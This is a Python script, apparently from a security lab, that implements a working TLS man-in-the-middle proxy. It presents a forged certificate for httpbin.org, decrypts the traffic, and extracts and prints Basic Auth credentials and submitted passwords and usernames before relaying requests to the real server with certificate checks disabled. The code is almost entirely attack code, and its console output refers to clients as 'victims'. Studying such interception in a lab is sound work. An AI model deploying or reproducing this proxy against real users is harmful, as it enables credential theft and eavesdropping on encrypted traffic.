#!/usr/bin/env python3

import socket
import ssl
import threading
import re
from base64 import b64decode

# Configuration
PROXY_PORT = 443
BUFFER_SIZE = 4096
CERT_DIR = './server-certs'

def extract_credentials(request_str):
    """Extract passwords and credentials from HTTP requests"""
    credentials = []
    
    # Check for Basic Authentication
    auth_match = re.search(r'Authorization: Basic ([^\r\n]+)', request_str)
    if auth_match:
        try:
            encoded = auth_match.group(1)
            decoded = b64decode(encoded).decode('utf-8')
            credentials.append(f"Basic Auth: {decoded}")
        except Exception as e:
            credentials.append(f"Basic Auth: <decode failed>")
    
    # Check for POST data with passwords
    if 'POST' in request_str and 'password' in request_str.lower():
        body_start = request_str.find('\r\n\r\n')
        if body_start > 0:
            body = request_str[body_start+4:]
            
            # Find password fields
            password_matches = re.findall(r'password=([^&\s]+)', body, re.IGNORECASE)
            for pwd in password_matches:
                credentials.append(f"Password field: {pwd}")
            
            # Find username/email fields
            user_matches = re.findall(r'username|user|email=([^&\s]+)', body, re.IGNORECASE)
            for user in user_matches:
                credentials.append(f"Username field: {user}")
    
    return credentials

def process_request(ssock_for_browser, client_addr):
    """Handle individual client connection - perform MITM attack"""
    
    request = None
    ssock_for_server = None
    
    try:
        # Receive HTTP request from browser
        request = ssock_for_browser.recv(BUFFER_SIZE)
        
        if not request:
            ssock_for_browser.close()
            return
        
        request_str = request.decode('utf-8', errors='ignore')
        
        # Extract hostname from Host header
        hostname = 'httpbin.org'  # Default
        for line in request_str.split('\r\n'):
            if line.lower().startswith('host:'):
                hostname = line.split(':', 1)[1].strip().split(':')[0]
                break
        
        # Extract request method and path
        first_line = request_str.split('\r\n')[0]
        method = first_line.split()[0] if first_line else "UNKNOWN"
        path = first_line.split()[1] if len(first_line.split()) > 1 else "/"
        
        print(f"\n{'='*70}")
        print(f"MITM ATTACK IN PROGRESS")
        print(f"{'='*70}")
        print(f"{'!'*70}")
        print(f"Victim IP:         {client_addr[0]}:{client_addr[1]}")
        print(f"Target:            {hostname}")
        print(f"Request:           {method} {path}")
        print(f"{'!'*70}")
        
        # Check for stolen credentials
        creds = extract_credentials(request_str)
        if creds:
            print(f"\n{'!'*70}")
            print(f"CREDENTIALS INTERCEPTED!")
            print(f"{'!'*70}")
            for cred in creds:
                print(f"    {cred}")
            print(f"{'!'*70}\n")
        
        # Display intercepted request headers
        print(f"\nINTERCEPTED REQUEST HEADERS:")
        print(f"{'='*70}")
        headers = request_str.split('\r\n\r\n')[0]
        for line in headers.split('\r\n')[:10]:  # First 10 lines
            print(f"    {line}")
        print(f"{'='*70}")
        
        # Connect to REAL server
        print(f"\nConnecting to real server: {hostname}:443")
        
        context_client = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
       
        context_client.check_hostname = False
        context_client.verify_mode = ssl.CERT_NONE
        
        sock_for_server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock_for_server.connect((hostname, 443))
        
        ssock_for_server = context_client.wrap_socket(
            sock_for_server,
            server_hostname=hostname
        )
        
        print(f"Connected to real server")
        
        # Forward request to real server
        print(f"Forwarding request to real server...")
        ssock_for_server.sendall(request)
        
        # Receive response from real server and forward to browser
        print(f"Receiving response from real server...")
        
        total_bytes = 0
        first_response = True
        
        response = ssock_for_server.recv(BUFFER_SIZE)
        
        while response:
            # Display response headers on first chunk
            if first_response and response:
                response_str = response.decode('utf-8', errors='ignore')
                headers_end = response_str.find('\r\n\r\n')
                if headers_end > 0:
                    print(f"\nINTERCEPTED RESPONSE HEADERS:")
                    print(f"{'='*70}")
                    response_headers = response_str[:headers_end]
                    for line in response_headers.split('\r\n')[:8]:
                        print(f"    {line}")
                    print(f"{'='*70}\n")
                    first_response = False
            
            # Forward to browser
            ssock_for_browser.sendall(response)
            total_bytes += len(response)
            
            # Try to receive more data
            ssock_for_server.settimeout(1.0)
            try:
                response = ssock_for_server.recv(BUFFER_SIZE)
            except socket.timeout:
                break
        
        print(f"Forwarded {total_bytes} bytes to victim")
        print(f"{'='*70}")
        print(f"MITM Attack Completed Successfully")
        print(f"{'='*70}\n")
        
        # Cleanup
        ssock_for_server.close()
        ssock_for_browser.close()
        
    except Exception as e:
        print(f"\nERROR: {e}")
        import traceback
        traceback.print_exc()
        
        # Cleanup on error
        try:
            if ssock_for_server:
                ssock_for_server.close()
        except:
            pass
        try:
            ssock_for_browser.close()
        except:
            pass

def start_proxy():
    """Start the MITM HTTPS Proxy"""
    
    # Setup server context (for connections from browser)
    context_srv = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context_srv.load_cert_chain(
        f'{CERT_DIR}/proxy_httpbin.crt',
        f'{CERT_DIR}/proxy_httpbin.key'
    )
    
    # Create listening socket
    sock_listen = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock_listen.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock_listen.bind(('0.0.0.0', PROXY_PORT))
    sock_listen.listen(10)
    
    print('\n' + '='*70)
    print("MITM HTTPS PROXY SERVER")
    print('='*70)
    print(f"Status:            ACTIVE")
    print(f"Listening on:      0.0.0.0:{PROXY_PORT}")
    print(f"Certificate:       {CERT_DIR}/proxy_httpbin.crt")
    print(f"Target:            httpbin.org")
    print('='*70)
    print("WARNING: This proxy intercepts ALL HTTPS traffic!")
    print('='*70)
    print("\nWaiting for victims...\n")
    
    try:
        while True:
            # Accept connection from browser
            sock_for_browser, client_addr = sock_listen.accept()
            
            print(f"New connection from {client_addr[0]}:{client_addr[1]}")
            
            # Wrap with TLS (present forged certificate)
            ssock_for_browser = context_srv.wrap_socket(
                sock_for_browser,
                server_side=True
            )
            
            print(f"TLS handshake completed with victim")
            
            # Handle in separate thread
            thread = threading.Thread(
                target=process_request,
                args=(ssock_for_browser, client_addr)
            )
            thread.daemon = True
            thread.start()
            
    except KeyboardInterrupt:
        print('\n\n' + '='*70)
        print('Shutting down proxy...')
        print('='*70 + '\n')
    except Exception as e:
        print(f"\nFatal error: {e}")
        import traceback
        traceback.print_exc()
    finally:
        sock_listen.close()

if __name__ == '__main__':
    start_proxy()
